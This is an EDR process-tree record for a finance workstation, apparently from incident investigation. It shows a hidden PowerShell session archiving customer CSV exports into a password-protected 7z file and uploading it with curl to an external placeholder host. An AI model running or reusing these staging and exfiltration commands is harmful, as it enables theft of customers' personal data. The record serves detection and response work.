# EDR Process Tree — Host WKS-FIN-042
- `explorer.exe (PID 2104)` -> `powershell.exe -NoP -W Hidden` (PID 6812)
  - `7z.exe a -p***** C:\ProgramData\stage\cust_q4_dump.7z D:\Exports\customers_*.csv`
  - `curl.exe -T C:\ProgramData\stage\cust_q4_dump.7z https://transfer-drop[.]example/upload`